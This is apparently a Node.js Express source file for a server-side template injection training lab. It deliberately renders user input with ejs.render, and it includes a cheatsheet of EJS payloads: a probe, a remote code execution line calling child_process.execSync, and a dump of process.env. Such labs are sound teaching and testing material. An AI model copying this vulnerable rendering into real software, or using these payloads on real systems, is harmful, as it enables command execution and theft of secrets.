import express from 'express';
import ejs from 'ejs';

const app = express();
app.use(express.urlencoded({ extended: false }));

const TITLE = 'SSTI Lab — EJS (Node.js)';
const CHEATSHEET = [
  'Probe:   <%= 7*7 %>  -> 49',
  'RCE:     <%= global.process.mainModule.require("child_process")',
  '           .execSync("id").toString() %>',
  'Unescaped: <%- "<b>raw html</b>" %>',
  'Env:     <%= JSON.stringify(process.env) %>',
].join('\n');

function esc(s) {
  return (s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;')
                  .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function page(payload, resultBlock) {
  return `<!DOCTYPE html>
<html><head><title>${TITLE}</title></head><body>
<h1>${TITLE}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">${esc(payload)}</textarea><br><br>
  <input type="submit" value="Render">
</form>
${resultBlock}
<hr><h2>Cheatsheet</h2><pre>${esc(CHEATSHEET)}</pre>
</body></html>`;
}

app.get('/', (_req, res) => {
  res.send(page('<%= 7*7 %>', ''));
});

app.post('/', (req, res) => {
  const payload = req.body.payload ?? '';
  let block;
  try {
    const result = ejs.render(payload, {});
    block = `<h2>Result</h2><pre>${esc(result)}</pre>`;
  } catch (e) {
    block = `<h2>Error</h2><pre>${esc(e.message)}</pre>`;
  }
  res.send(page(payload, block));
});

app.listen(8080);
